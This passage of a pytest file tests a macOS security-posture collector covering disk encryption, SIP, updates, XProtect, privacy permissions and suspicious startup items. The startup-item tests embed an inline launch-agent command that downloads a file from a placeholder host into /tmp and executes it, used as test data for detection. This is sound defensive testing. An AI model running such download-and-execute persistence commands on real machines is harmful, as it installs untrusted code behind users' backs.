import itertools
import json
import re
from datetime import datetime, timezone
from pathlib import Path

import pytest

from exposure_graph.collectors import macos
from exposure_graph.collectors.macos import (
    LOGIN_ITEMS_URL, PROFILES_URL, SCREEN_LOCK_OFF, SOFTWARE_UPDATE_URL, LaunchItem, MacOSCollector,
    PendingUpdate, classify_update, inline_command, latest_xprotect, launch_target, local_device_id,
    location_concerns, parse_assessment, parse_btm, parse_filevault, parse_firewall, parse_gatekeeper,
    parse_install_history, parse_launch_item, parse_launchctl_disabled, parse_mdm_enrollment,
    parse_profiles_list, parse_screen_lock, parse_sip, parse_softwareupdate, parse_timestamp,
    parse_xprotect_version, redact_path,
)
from exposure_graph.graph.model import EdgeType, Graph, NodeType
from exposure_graph.model import CollectorResult, Effort, ScanContext, Severity, SourceStatus
from fixtures.macos_outputs import (
    BROWSER_UPDATE, BTM_HIDDEN_ITEM, BTM_OUTPUT, ENROLLED, FILEVAULT_DECRYPTING, FILEVAULT_DEFERRED,
    FILEVAULT_ENCRYPTING, FILEVAULT_OFF, FIREWALL_BLOCK_ALL, GATEKEEPER_OFF, HOME, IOREG_OUTPUT, LW,
    NO_PROFILES, NOT_ENROLLED, NOW, OS_PATCH, OS_UPGRADE, SECURITY_RESPONSE, SIP_CUSTOM, SIP_DISABLED,
    SIP_ENABLED, SOFTWAREUPDATE_LEGACY, SOFTWAREUPDATE_NONE, SOFTWAREUPDATE_UNREACHABLE, SU, TWO_PROFILES,
    USER_TCC_DB, USERNAME, XPROTECT_OLD, FakeRunner, MacTree, codesign, defaults_missing, defaults_value,
    failed, healthy_mac, install_history, launchctl_disabled, ok, risky_mac, screen_lock, softwareupdate,
    spctl_assess, xprotect_version,
)

JARGON = re.compile(r"\b(SIP|TCC|XProtect|Gatekeeper|FileVault|launchd|MDM|SSH|kTCC\w*)\b")
HISTORY = ("system_profiler", "SPInstallHistoryDataType", "-json")
UTC = timezone.utc


@pytest.fixture
def tree(tmp_path):
    """A fake Mac with empty privacy databases (as Full Disk Access would show them)."""
    t = MacTree(tmp_path)
    t.tcc([], system=False)
    t.tcc([], system=True)
    return t


def scan(tree, runner, clock=lambda: NOW, events=None, **options):
    ctx = ScanContext(home=Path(HOME), device_id="device:test", runner=runner, clock=clock,
                      progress=(events.append if events is not None else lambda e: None))
    options.setdefault("btm", True)
    result = MacOSCollector(root=tree.root, **options).collect(ctx)
    # Rules every result keeps: no user name anywhere, and every finding is plain and fixable.
    assert USERNAME not in json.dumps(result.to_dict())
    for f in result.findings:
        assert f.source == "macos" and f.asset == "device:test" and f.key
        assert f.why and f.remediation.action and not JARGON.search(f.title), f.title
        assert f.remediation.url is None or f.remediation.url.startswith("x-apple.systempreferences:")
    return result


def only(result, exposure_type):
    matches = [f for f in result.findings if f.exposure_type == exposure_type]
    assert len(matches) == 1, [f.exposure_type for f in result.findings]
    return matches[0]


# --- parsers ---


@pytest.mark.parametrize("text,state", [
    ("FileVault is On.\n", "on"),
    ("FileVault is Off.\n", "off"),
    (FILEVAULT_ENCRYPTING.stdout, "encrypting"),
    (FILEVAULT_DECRYPTING.stdout, "decrypting"),
    (FILEVAULT_DEFERRED.stdout, "off"),
    ("Error: unable to read status\n", None),
])
def test_parse_filevault(text, state):
    assert parse_filevault(text) == state


def test_parse_simple_settings():
    assert parse_gatekeeper("assessments enabled\n") is True
    assert parse_gatekeeper("assessments disabled\n") is False
    assert parse_gatekeeper("spctl: unrecognized option\n") is None
    assert parse_firewall("Firewall is enabled. (State = 1)\n") == 1
    assert parse_firewall("Firewall is enabled. (State = 2)\n") == 2
    assert parse_firewall("Firewall is disabled. (State = 0)\n") == 0
    assert parse_firewall("Firewall is enabled.\n") == 1
    assert parse_firewall("") is None


def test_parse_sip():
    assert parse_sip(SIP_ENABLED.stdout) == ("enabled", [])
    assert parse_sip(SIP_DISABLED.stdout) == ("disabled", [])
    # "Apple Internal" is off on every customer Mac, so it doesn't count.
    assert parse_sip(SIP_CUSTOM.stdout) == ("custom", ["Filesystem Protections"])
    custom_but_on = ("System Integrity Protection status: enabled (Custom Configuration).\n\n"
                     "\tKext Signing: enabled\n\tApple Internal: disabled\n")
    assert parse_sip(custom_but_on) == ("enabled", [])
    assert parse_sip("csrutil: failed to read\n") is None


def test_parse_softwareupdate_formats():
    pending = parse_softwareupdate(softwareupdate(OS_PATCH, BROWSER_UPDATE).stdout)
    assert pending == [PendingUpdate("macOS Sequoia 15.3-24D60", "macOS Sequoia 15.3", "15.3", True),
                       PendingUpdate("Safari18.3SequoiaAuto-18.3", "Safari", "18.3", False)]
    assert [u.name for u in pending] == ["macOS Sequoia 15.3", "Safari 18.3"]
    assert parse_softwareupdate(SOFTWAREUPDATE_NONE.stdout + SOFTWAREUPDATE_NONE.stderr) == []
    assert parse_softwareupdate(SOFTWAREUPDATE_UNREACHABLE.stderr) is None
    assert parse_softwareupdate(SOFTWAREUPDATE_LEGACY.stdout) == [
        PendingUpdate("Security Update 2019-004-10.13.6", "Security Update 2019-004", "10.13.6", True)]


@pytest.mark.parametrize("update,installed,kind", [
    (OS_PATCH, "15.2", "os"),
    (OS_UPGRADE, "15.2", "upgrade"),
    (OS_UPGRADE, None, "os"),  # without the installed version, assume it's needed
    (BROWSER_UPDATE, "15.2", "other"),
    (SECURITY_RESPONSE, "15.2", "security"),
    (("macOS Catalina 10.15.7-19H2", "macOS Catalina 10.15.7", "10.15.7", True), "10.14.6", "upgrade"),
    (("macOS Mojave 10.14.6-18G103", "macOS Mojave 10.14.6", "10.14.6", True), "10.14.5", "os"),
])
def test_classify_update(update, installed, kind):
    assert classify_update(PendingUpdate(*update), installed) == kind


@pytest.mark.parametrize("text,expected", [
    ("2026-05-20T08:00:00Z", datetime(2026, 5, 20, 8, tzinfo=UTC)),
    ("2026-05-20T10:00:00+02:00", datetime(2026, 5, 20, 8, tzinfo=UTC)),
    ("2026-05-20 03:00:00 -0500", datetime(2026, 5, 20, 8, tzinfo=UTC)),
    ("2026-05-20T08:00:00", datetime(2026, 5, 20, 8, tzinfo=UTC)),
    ("2026-05-20T08:00:00.123Z", datetime(2026, 5, 20, 8, tzinfo=UTC)),
    ("2026-05-20", datetime(2026, 5, 20, tzinfo=UTC)),
    ("2026-13-40T00:00:00Z", None),
    ("yesterday", None),
])
def test_parse_timestamp(text, expected):
    assert parse_timestamp(text) == expected


def test_xprotect_dates_and_versions():
    entries = parse_install_history(install_history(
        ("XProtectPlistConfigData", "2026-05-01T08:00:00Z", "5290"),
        ("XProtectCloudKitUpdate", "2026-05-10T08:00:00Z", "5300"),
        ("XProtectPayloads", "2026-05-20T08:00:00Z", "150"),  # the Remediator: newest, own versions
        ("XProtectPlistConfigData", "not a date", "9999"),
    ).stdout)
    assert latest_xprotect(entries) == (datetime(2026, 5, 20, 8, tzinfo=UTC), "5300")
    assert latest_xprotect(parse_install_history(install_history().stdout)) is None
    assert parse_install_history("not json") is None
    assert parse_install_history('{"SPApplicationsDataType": []}') is None
    assert parse_xprotect_version("Version: 5301 Installed: 2026-05-30 10:00:00 +0000\n") == (
        "5301", datetime(2026, 5, 30, 10, tzinfo=UTC))
    assert parse_xprotect_version("xprotect: unknown command\n") is None


def test_parse_launchctl_disabled():
    modern = parse_launchctl_disabled(launchctl_disabled({"com.openssh.sshd": True}).stdout)
    assert modern["com.openssh.sshd"] is False and modern["com.apple.screensharing"] is True
    legacy_output = launchctl_disabled({"com.apple.screensharing": True}, legacy=True)
    legacy = parse_launchctl_disabled(legacy_output.stdout)
    assert legacy["com.apple.screensharing"] is False and legacy["com.openssh.sshd"] is True
    assert parse_launchctl_disabled("\n\tdisabled services = {\n\t}\n") == {}
    assert parse_launchctl_disabled("Unrecognized subcommand: print-disabled\n") is None


@pytest.mark.parametrize("delay,seconds", [
    ("immediate", 0), ("300 seconds", 300), ("3600 seconds", 3600), ("off", SCREEN_LOCK_OFF),
])
def test_parse_screen_lock(delay, seconds):
    assert parse_screen_lock(screen_lock(delay).stderr) == seconds
    assert parse_screen_lock("usage: sysadminctl -screenLock ...") is None


def test_parse_profiles():
    assert parse_mdm_enrollment(NOT_ENROLLED.stdout) is False
    assert parse_mdm_enrollment(ENROLLED.stdout) is True
    assert parse_mdm_enrollment("profiles: error\n") is None
    assert parse_profiles_list(NO_PROFILES.stdout) == (0, [])
    assert parse_profiles_list(TWO_PROFILES.stdout) == (2, ["com.example.proxy", "com.example.rootca"])
    system_level = ("_computerlevel[1] attribute: profileIdentifier: com.example.wifi\n"
                    "There are 1 configuration profiles installed\n")
    assert parse_profiles_list(system_level) == (1, ["com.example.wifi"])
    assert parse_profiles_list("profiles: this command requires root\n") is None


@pytest.mark.parametrize("result,expected", [
    (ok("", "/Applications/A.app: accepted\nsource=Notarized Developer ID\n"),
     ("accepted", "Notarized Developer ID")),
    (failed(3, "/Applications/B.app: rejected\nsource=no usable signature\n"),
     ("rejected", "no usable signature")),
    (failed(3, "/Applications/C.app: rejected\nsource=Unnotarized Developer ID\n"),
     ("rejected", "Unnotarized Developer ID")),
    (ok("", "/Applications/D.app: accepted\noverride=security disabled\n"), ("unknown", "")),
    (failed(3, "/Applications/E.app: rejected (the code is valid but does not seem to be an app)\n"),
     ("unknown", "")),
    (failed(1, "/Applications/F.app: a sealed resource is missing or invalid\n"), ("unknown", "")),
    (failed(124, "spctl: timed out after 10s"), ("unknown", "")),
])
def test_parse_assessment(result, expected):
    assert parse_assessment(result) == expected


def test_parse_btm():
    items = parse_btm(BTM_OUTPUT.stdout)
    assert [(i.identifier, i.name, i.kind, i.enabled, i.path, i.developer) for i in items] == [
        ("com.example.sync", "Example Sync", "app", True, "/Applications/Example Sync.app", "Example Corp"),
        ("com.example.updater", "com.example.updater.plist", "legacy agent", False,
         "/Library/Application Support/Example/updater", ""),
    ]
    assert parse_btm("") is None
    assert parse_btm("Error: this operation requires root\n") is None


def test_parse_launch_item_and_target():
    item = parse_launch_item({"Label": "com.example.a", "ProgramArguments": ["/opt/a", "--flag"],
                              "RunAtLoad": True, "KeepAlive": {"SuccessfulExit": False}})
    assert item == LaunchItem("com.example.a", "/opt/a", ("/opt/a", "--flag"), True, True, False)
    assert parse_launch_item({"Program": "/opt/b"}, "fallback").label == "fallback"
    assert parse_launch_item({"Label": "no.program"}) is None
    assert parse_launch_item(["not", "a", "dict"]) is None
    assert launch_target(LaunchItem("a", "/usr/local/bin/tool")) == ("/usr/local/bin/tool", False)
    assert launch_target(LaunchItem("b", "/bin/bash", ("/bin/bash", "/Users/Shared/run.sh"))) == (
        "/Users/Shared/run.sh", True)
    env = LaunchItem("c", "/usr/bin/env", ("/usr/bin/env", "python3", "-u", "/opt/x/a.py"))
    assert launch_target(env) == ("/opt/x/a.py", True)
    inline = LaunchItem("d", "/bin/sh", ("/bin/sh", "-c", "curl -so /tmp/x https://example.com && /tmp/x"))
    assert launch_target(inline) == ("/bin/sh", False)
    assert inline_command(inline) == "curl -so /tmp/x https://example.com && /tmp/x"
    assert inline_command(LaunchItem("e", "/opt/a", ("/opt/a", "-c", "/tmp/x"))) is None  # not an interpreter


def test_location_concerns_and_redaction():
    assert location_concerns("/private/tmp/x") == ["temporary_folder"]
    assert location_concerns("/Users/Shared/.x/agent") == ["shared_folder", "hidden_path"]
    assert location_concerns("/usr/local/../../tmp/x") == ["temporary_folder"]
    assert location_concerns("/Applications/Example.app/Contents/MacOS/example") == []
    assert redact_path(f"{HOME}/.local/bin/tool", HOME) == "~/.local/bin/tool"
    assert redact_path("/Users/someone/bin/tool", HOME) == "/Users/<user>/bin/tool"
    assert redact_path("/System/Volumes/Data/Users/someone/x", HOME) == "/System/Volumes/Data/Users/<user>/x"
    assert redact_path("/Users/Shared/tool", HOME) == "/Users/Shared/tool"
    assert redact_path("/Library/Example", HOME) == "/Library/Example"


def test_local_device_id_hashes_the_hardware_uuid():
    device = local_device_id(FakeRunner({("ioreg", "-rd1", "-c", "IOPlatformExpertDevice"): IOREG_OUTPUT}))
    assert re.fullmatch(r"device:[0-9a-f]{16}", device) and "4444" not in device
    assert local_device_id(FakeRunner({("ioreg",): IOREG_OUTPUT})) == device
    assert local_device_id(FakeRunner()) == "device:local"


# --- whole scans ---


def test_healthy_mac_is_ok_and_reports_progress(tree):
    tree.file("/Applications/Example.app/Contents/MacOS/helper")
    tree.launch_item("/Library/LaunchAgents", "com.example.helper",
                     program="/Applications/Example.app/Contents/MacOS/helper")
    tree.app("/Applications", "Example", "com.example.app")
    events = []
    result = scan(tree, healthy_mac(), events=events)
    assert result.status == SourceStatus.OK, result.notes
    assert result.findings == [] and result.notes == []
    device = result.nodes[0]
    assert (device.id, device.type, device.label) == ("device:test", NodeType.DEVICE, "This Mac")
    assert device.attrs == {
        "os": "macOS", "os_version": "15.2", "filevault": "on", "gatekeeper": True, "sip": "enabled",
        "firewall": "on", "remote_login": False, "screen_sharing": False, "screen_lock_delay": 0,
        "guest_account": False, "auto_login": False, "auto_security_updates": True,
        "xprotect_updated": "2026-05-25", "xprotect_version": "5300", "mdm_enrolled": False,
    }
    assert result.stats["checks_run"] == 17 and result.stats["checks_skipped"] == 0
    assert result.stats["launch_items"] == 1 and result.stats["apps_assessed"] == 1
    assert result.stats["login_items"] == 2 and result.stats["updates_pending"] == 0
    assert [e.stage for e in events] == [
        "settings", "updates", "privacy", "startup_items", "profiles", "apps", "done"]
    assert all(e.source == "macos" for e in events)


def test_risky_mac_reports_each_problem(tree):
    result = scan(tree, risky_mac())
    assert {f.exposure_type: f.severity for f in result.findings} == {
        "os_updates_pending": Severity.HIGH,
        "auto_security_updates_off": Severity.MEDIUM,
        "filevault_off": Severity.HIGH,
        "gatekeeper_off": Severity.MEDIUM,
        "sip_off": Severity.HIGH,
        "firewall_off": Severity.LOW,
        "xprotect_stale": Severity.MEDIUM,
        "remote_login_on": Severity.MEDIUM,
        "screen_sharing_on": Severity.MEDIUM,
        "screen_lock_off": Severity.MEDIUM,
        "guest_account_on": Severity.LOW,
        "auto_login_on": Severity.HIGH,
        "configuration_profiles_installed": Severity.MEDIUM,
    }
    assert len({f.id for f in result.findings}) == len(result.findings)
    filevault = only(result, "filevault_off")
    assert 0.45 <= filevault.risk <= 0.55 and filevault.remediation.effort == Effort.MEDIUM
    assert only(result, "auto_login_on").evidence == {"auto_login": True}
    assert result.status == SourceStatus.PARTIAL  # app signatures can't be judged with Gatekeeper off
    back = CollectorResult.from_dict(json.loads(json.dumps(result.to_dict())))
    assert back.to_dict() == result.to_dict()


def test_only_ways_in_start_attack_paths(tree):
    """Physical access, possible malware and network logins start paths at the device; missing
    defenses (updates, Gatekeeper, SIP, XProtect) and per-app grants don't (graph/paths.py)."""
    result = scan(tree, risky_mac())
    starts = {f.exposure_type for f in result.findings if f.entry_points is None}
    assert starts == {"filevault_off", "remote_login_on", "screen_sharing_on", "screen_lock_off",
                      "auto_login_on"}
    assert all(f.entry_points == () for f in result.findings if f.exposure_type not in starts)


def test_not_a_mac_is_skipped_without_running_anything_else(tmp_path):
    runner = FakeRunner()  # every command missing, as on Linux CI
    result = scan(MacTree(tmp_path), runner)
    assert result.status == SourceStatus.SKIPPED
    assert result.notes == ["Not a Mac; device checks skipped"]
    assert result.findings == [] and [n.type for n in result.nodes] == [NodeType.DEVICE]
    assert [argv for argv, _ in runner.calls] == [("sw_vers", "-productVersion")]


def test_mac_missing_every_other_tool_degrades_instead_of_failing(tmp_path):
    result = scan(MacTree(tmp_path), FakeRunner({("sw_vers", "-productVersion"): ok("15.2\n")}))
    assert result.status == SourceStatus.PARTIAL and result.findings == []
    assert result.nodes[0].attrs == {"os": "macOS", "os_version": "15.2"}
    for note in ("Couldn't read the disk encryption (FileVault) status",
                 "Couldn't check for software updates (Apple's update server may be unreachable)",
                 "Couldn't find the app privacy permissions databases",
                 "Couldn't list login items; startup agents and daemons were still checked"):
        assert note in result.notes
    assert result.stats["checks_skipped"] >= 13


@pytest.mark.parametrize("output,severity,title", [
    (softwareupdate(OS_PATCH, BROWSER_UPDATE), Severity.HIGH, "A security update is waiting to be installed"),
    (softwareupdate(SECURITY_RESPONSE, OS_PATCH), Severity.HIGH,
     "2 security updates are waiting to be installed"),
    (softwareupdate(BROWSER_UPDATE), Severity.MEDIUM, "A software update is waiting to be installed"),
    (softwareupdate(OS_UPGRADE), Severity.MEDIUM, "A newer version of macOS is available"),
])
def test_pending_updates(tree, output, severity, title):
    runner = healthy_mac().set(("softwareupdate", "--list"), output)
    f = only(scan(tree, runner), "os_updates_pending")
    assert (f.severity, f.title, f.remediation.url) == (severity, title, SOFTWARE_UPDATE_URL)
    assert runner.timeout_for("softwareupdate") == 90


def test_pending_update_evidence_and_unreachable_server(tree):
    runner = healthy_mac().set(("softwareupdate", "--list"), softwareupdate(OS_PATCH, BROWSER_UPDATE))
    f = only(scan(tree, runner), "os_updates_pending")
    assert f.evidence == {"count": 2, "security": 1, "updates": ["macOS Sequoia 15.3", "Safari 18.3"],
                          "restart_required": True, "os_version": "15.2"}
    result = scan(tree, healthy_mac().set(("softwareupdate", "--list"), SOFTWAREUPDATE_UNREACHABLE))
    assert result.findings == []
    assert result.notes == ["Couldn't check for software updates (Apple's update server may be unreachable)"]


@pytest.mark.parametrize("values,severity", [
    ({"CriticalUpdateInstall": "0"}, Severity.MEDIUM),
    ({"ConfigDataInstall": "0"}, Severity.MEDIUM),
    ({"CriticalUpdateInstall": "0", "ConfigDataInstall": "0"}, Severity.HIGH),
    ({"AutomaticCheckEnabled": "0"}, Severity.HIGH),
])
def test_automatic_security_updates_off(tree, values, severity):
    runner = healthy_mac()
    for key, value in values.items():
        runner.set(("defaults", "read", SU, key), defaults_value(value))
    assert only(scan(tree, runner), "auto_security_updates_off").severity == severity


def test_automatic_update_settings_missing_or_unreadable(tree):
    runner = healthy_mac().set(("defaults", "read", SU, "CriticalUpdateInstall"),
                               defaults_missing(SU, "CriticalUpdateInstall"))  # missing means on
    assert scan(tree, runner).findings == []
    runner = healthy_mac().set(("defaults", "read", SU, "ConfigDataInstall"), defaults_value("maybe"))
    result = scan(tree, runner)
    assert result.findings == [] and result.notes == ["Couldn't read the automatic update settings"]


@pytest.mark.parametrize("output,title,severity", [
    (FILEVAULT_OFF, "Your disk isn't encrypted", Severity.HIGH),
    (FILEVAULT_DECRYPTING, "Disk encryption is being turned off", Severity.HIGH),
    (FILEVAULT_DEFERRED, "Disk encryption hasn't finished turning on", Severity.MEDIUM),
])
def test_filevault_not_protecting_the_disk(tree, output, title, severity):
    f = only(scan(tree, healthy_mac().set(("fdesetup", "status"), output)), "filevault_off")
    assert (f.title, f.severity) == (title, severity)


def test_filevault_encrypting_and_unknown(tree):
    result = scan(tree, healthy_mac().set(("fdesetup", "status"), FILEVAULT_ENCRYPTING))
    assert result.findings == [] and result.nodes[0].attrs["filevault"] == "encrypting"
    result = scan(tree, healthy_mac().set(("fdesetup", "status"), ok("Error: unexpected\n")))
    assert result.findings == [] and result.notes == ["Couldn't read the disk encryption (FileVault) status"]


def test_partial_system_protection_and_blocking_firewall(tree):
    runner = healthy_mac().set(("csrutil", "status"), SIP_CUSTOM) \
        .set(("/usr/libexec/ApplicationFirewall/socketfilterfw", "--getglobalstate"), FIREWALL_BLOCK_ALL)
    result = scan(tree, runner)
    f = only(result, "sip_off")
    assert f.severity == Severity.MEDIUM and f.evidence["disabled_protections"] == ["Filesystem Protections"]
    assert f.remediation.effort == Effort.HIGH and f.remediation.url is None
    assert "csrutil enable" in f.remediation.detail
    assert result.nodes[0].attrs["firewall"] == "block_all"


def test_xprotect_freshness(tree):
    runner = healthy_mac().set(HISTORY, XPROTECT_OLD)
    f = only(scan(tree, runner), "xprotect_stale")
    assert f.title == "Malware protection hasn't updated in 142 days" and f.severity == Severity.MEDIUM
    assert f.evidence == {"days_since_update": 142, "last_update": "2026-01-10", "version": "5200"}
    assert f.remediation.action == "Check for updates so your Mac fetches new malware definitions"
    off = healthy_mac().set(HISTORY, XPROTECT_OLD).set(("defaults", "read", SU, "ConfigDataInstall"),
                                                       defaults_value("0"))
    assert only(scan(tree, off), "xprotect_stale").remediation.action == (
        "Turn on automatic installation of security responses and system files")
    # macOS 15+ also reports the last update itself, and a newer date there wins.
    runner.set(("xprotect", "version"), xprotect_version("5310", "2026-05-30 10:00:00 +0000"))
    result = scan(tree, runner)
    assert result.findings == [] and result.nodes[0].attrs["xprotect_version"] == "5310"
    fresh = healthy_mac()
    assert scan(tree, fresh).findings == []
    assert not fresh.called("xprotect")  # only asked when install history looks stale


def test_xprotect_unknown_degrades(tree):
    result = scan(tree, healthy_mac().set(HISTORY, ok("not json")))
    assert result.notes == ["Couldn't tell when the built-in malware protection (XProtect) last updated"]


def test_privacy_permissions_become_findings_nodes_and_edges(tree):
    tree.tcc([
        ("kTCCServiceCamera", "us.zoom.xos", 0, True),
        ("kTCCServiceMicrophone", "us.zoom.xos", 0, True),
        ("kTCCServiceMicrophone", "com.example.recorder", 0, False),  # denied
        ("kTCCServiceCamera", "com.apple.FaceTime", 0, True),  # Apple's own
        ("kTCCServiceReminders", "com.example.todo", 0, True),  # not a permission we track
    ], system=False)
    tree.tcc([
        ("kTCCServiceSystemPolicyAllFiles", "com.example.backup", 0, True),
        ("kTCCServiceSystemPolicyAllFiles", f"{HOME}/bin/sync-tool", 1, True),
        ("kTCCServiceSystemPolicyAllFiles", "com.apple.Terminal", 0, True),
        ("kTCCServiceScreenCapture", "us.zoom.xos", 0, True),
        ("kTCCServiceAccessibility", "com.example.windows", 0, True),
        ("kTCCServicePostEvent", "com.example.remote", 0, True),
        ("kTCCServiceListenEvent", "com.example.keys", 0, True),
        ("kTCCServiceListenEvent", "com.example.blocked", 0, False),
    ], system=True)
    result = scan(tree, healthy_mac())
    assert result.status == SourceStatus.OK
    found = {f.exposure_type: f for f in result.findings}
    assert set(found) == {"apps_with_full_disk_access", "apps_can_record_screen", "apps_with_accessibility",
                          "apps_with_input_monitoring", "apps_with_camera_or_mic"}
    fda = found["apps_with_full_disk_access"]
    assert (fda.title, fda.severity) == ("2 apps can read all your files", Severity.MEDIUM)
    assert fda.evidence == {"count": 2, "apps": ["com.example.backup", "~/bin/sync-tool"]}
    assert fda.remediation.url == "x-apple.systempreferences:com.apple.preference.security?Privacy_AllFiles"
    assert found["apps_can_record_screen"].title == "1 app can record your screen"
    assert found["apps_with_accessibility"].evidence["apps"] == ["com.example.remote", "com.example.windows"]
    assert found["apps_with_input_monitoring"].evidence["apps"] == ["com.example.keys"]
    cam = found["apps_with_camera_or_mic"]
    assert cam.severity == Severity.LOW
    assert cam.evidence == {"count": 1, "apps": ["us.zoom.xos"], "camera": ["us.zoom.xos"],
                            "microphone": ["us.zoom.xos"]}
    edges = {e.src: e for e in result.edges}
    assert all(e.type == EdgeType.GRANTED and e.dst == "device:test" for e in result.edges)
    assert edges["app:us.zoom.xos"].attrs == {"permissions": ["camera", "microphone", "screen_recording"]}
    apps = {n.label: n for n in result.nodes if n.type == NodeType.APP}
    assert set(apps) == {"us.zoom.xos", "com.example.backup", "~/bin/sync-tool", "com.example.windows",
                         "com.example.remote", "com.example.keys"}
    assert re.fullmatch(r"app:[0-9a-f]{16}", apps["~/bin/sync-tool"].id)
    assert result.stats["apps_with_permissions"] == 6
    graph = Graph()
    graph.merge(result.nodes, result.edges)  # every edge points at a node in the result
    assert len(graph.in_edges("device:test")) == 6


def test_privacy_permissions_legacy_schema(tree):
    tree.tcc([("kTCCServiceCamera", "com.example.cam", 0, True),
              ("kTCCServiceMicrophone", "com.example.mic", 0, False)], system=False, legacy=True)
    tree.tcc([("kTCCServiceAccessibility", "com.example.helper", 0, True)], system=True, legacy=True)
    result = scan(tree, healthy_mac())
    assert {f.exposure_type: f.evidence["apps"] for f in result.findings} == {
        "apps_with_camera_or_mic": ["com.example.cam"], "apps_with_accessibility": ["com.example.helper"]}


def test_without_full_disk_access_other_checks_still_run(tree, monkeypatch):
    def no_access(path):
        raise PermissionError(1, "Operation not permitted")

    monkeypatch.setattr(macos, "open_sqlite_copy", no_access)
    result = scan(tree, healthy_mac().set(("fdesetup", "status"), FILEVAULT_OFF))
    assert result.status == SourceStatus.PARTIAL
    assert result.notes == ["Full Disk Access isn't granted, so app privacy permissions weren't checked"]
    assert result.stats["needs_full_disk_access"] == 1
    assert [f.exposure_type for f in result.findings] == ["filevault_off"]


@pytest.mark.parametrize("broken", [b"this is not a database", None])
def test_unreadable_privacy_database_degrades(tree, broken):
    if broken is None:  # a database whose access table has an unknown shape
        import sqlite3
        tree.path(USER_TCC_DB).unlink()
        conn = sqlite3.connect(tree.path(USER_TCC_DB))
        conn.execute("CREATE TABLE access (service TEXT, client TEXT)")
        conn.commit()
        conn.close()
    else:
        tree.file(USER_TCC_DB, broken)
    tree.tcc([("kTCCServiceAccessibility", "com.example.helper", 0, True)], system=True)
    result = scan(tree, healthy_mac())
    assert result.notes == ["Couldn't read the app privacy permissions database"]
    assert [f.exposure_type for f in result.findings] == ["apps_with_accessibility"]  # the other one was read


def test_startup_items(tree):
    tree.file("/usr/bin/open")
    tree.file("/Applications/Example.app/Contents/MacOS/helper")
    tree.launch_item("/Library/LaunchAgents", "com.example.helper",
                     program="/Applications/Example.app/Contents/MacOS/helper")  # fine
    tree.launch_item(f"{HOME}/Library/LaunchAgents", "com.example.opener",
                     arguments=["/usr/bin/open", "-a", "Example"])  # Apple's program: no signature check
    tree.file("/Library/Application Support/.hidden/agentd")
    tree.launch_item("/Library/LaunchDaemons", "com.hidden.agentd",
                     program="/Library/Application Support/.hidden/agentd", KeepAlive=True)
    tree.file("/private/tmp/updater")
    tree.launch_item("/Library/LaunchAgents", "com.example.tmp", arguments=["/private/tmp/updater"])
    tree.file("/Users/Shared/.cache/run.sh")
    tree.launch_item("/Library/LaunchAgents", "com.shared.script", binary=True,
                     arguments=["/bin/bash", "/Users/Shared/.cache/run.sh"])
    tree.file("/usr/local/bin/tool")
    tree.launch_item(f"{HOME}/Library/LaunchAgents", "com.example.tool", program="/usr/local/bin/tool")
    tree.launch_item("/Library/LaunchDaemons", "com.gone.helper",
                     program="/Library/PrivilegedHelperTools/com.gone.helper")
    tree.file(f"{HOME}/.local/bin/sync")
    tree.launch_item(f"{HOME}/Library/LaunchAgents", "com.example.sync", program=f"{HOME}/.local/bin/sync")
    tree.path("/Library/LaunchAgents/broken.plist").write_bytes(b"<plist><dict><key>Label")
    tree.launch_item("/Library/LaunchAgents", "com.example.noprogram")
    unsigned = {"/Library/Application Support/.hidden/agentd", "/usr/local/bin/tool"}
    runner = healthy_mac().set(("codesign", "--verify"), codesign(unsigned))
    result = scan(tree, runner)
    items = {f.key: f for f in result.findings if f.exposure_type == "suspicious_launch_item"}
    assert {k: (f.severity, f.evidence["reasons"]) for k, f in items.items()} == {
        "com.hidden.agentd": (Severity.HIGH, ["hidden_path", "unsigned"]),
        "com.example.tmp": (Severity.MEDIUM, ["temporary_folder"]),
        "com.shared.script": (Severity.HIGH, ["shared_folder", "hidden_path", "script"]),
        "com.example.tool": (Severity.MEDIUM, ["unsigned"]),
        "com.gone.helper": (Severity.LOW, ["missing_program"]),
        "com.example.sync": (Severity.MEDIUM, ["hidden_path"]),
    }
    hidden = items["com.hidden.agentd"]
    assert hidden.title == ("A program without a valid signature starts automatically from an unusual "
                            "folder (com.hidden.agentd)")
    assert (hidden.evidence["kind"], hidden.evidence["keep_alive"], hidden.evidence["signed"]) == (
        "daemon", True, False)
    assert hidden.remediation.url == LOGIN_ITEMS_URL and "administrator" in hidden.remediation.detail
    assert items["com.gone.helper"].remediation.action == "Delete this leftover startup item"
    sync = items["com.example.sync"]
    assert (sync.evidence["kind"], sync.evidence["program"], sync.evidence["plist"]) == (
        "user agent", "~/.local/bin/sync", "~/Library/LaunchAgents/com.example.sync.plist")
    assert result.stats["launch_items"] == 8 and result.stats["launch_items_skipped"] == 2
    assert result.stats["launch_items_suspicious"] == 6 and result.stats["codesign_checks"] == 5
    checked = {argv[-1] for argv in runner.called("codesign")}
    assert "/usr/bin/open" not in checked and "/Users/Shared/.cache/run.sh" not in checked


def test_startup_item_arguments(tree):
    tree.file("/bin/sh")
    tree.file("/opt/example/agent")
    tree.launch_item("/Library/LaunchAgents", "com.example.logs",
                     arguments=["/opt/example/agent", "--log", "/tmp/agent.log"])  # a log path is fine
    tree.launch_item("/Library/LaunchAgents", "com.example.inline",
                     arguments=["/bin/sh", "-c", "curl -so /tmp/.x https://example.com/x && /tmp/.x"])
    f = only(scan(tree, healthy_mac()), "suspicious_launch_item")
    assert (f.key, f.severity, f.evidence["reasons"]) == ("com.example.inline", Severity.MEDIUM,
                                                          ["temporary_folder"])


def test_startup_item_names_never_carry_the_account_name(tree):
    tree.file(f"{HOME}/.backup/run")
    tree.launch_item(f"{HOME}/Library/LaunchAgents", f"com.{USERNAME}.backup", program=f"{HOME}/.backup/run")
    f = only(scan(tree, healthy_mac()), "suspicious_launch_item")  # scan() checks the name is nowhere
    assert f.key == "com.<user>.backup"
    assert f.evidence["plist"] == "~/Library/LaunchAgents/com.<user>.backup.plist"


def test_unreadable_program_is_not_called_unsigned(tree):
    tree.file("/Library/PrivilegedHelperTools/com.example.helper")
    tree.launch_item("/Library/LaunchDaemons", "com.example.helper",
                     program="/Library/PrivilegedHelperTools/com.example.helper")
    denied = failed(1, "/Library/PrivilegedHelperTools/com.example.helper: Permission denied\n")
    assert scan(tree, healthy_mac().set(("codesign", "--verify"), denied)).findings == []


def test_disabled_startup_item_is_less_urgent(tree):
    tree.file("/usr/local/bin/tool")
    tree.launch_item("/Library/LaunchAgents", "com.example.tool", program="/usr/local/bin/tool",
                     Disabled=True)
    result = scan(tree, healthy_mac().set(("codesign", "--verify"), codesign({"/usr/local/bin/tool"})))
    f = only(result, "suspicious_launch_item")
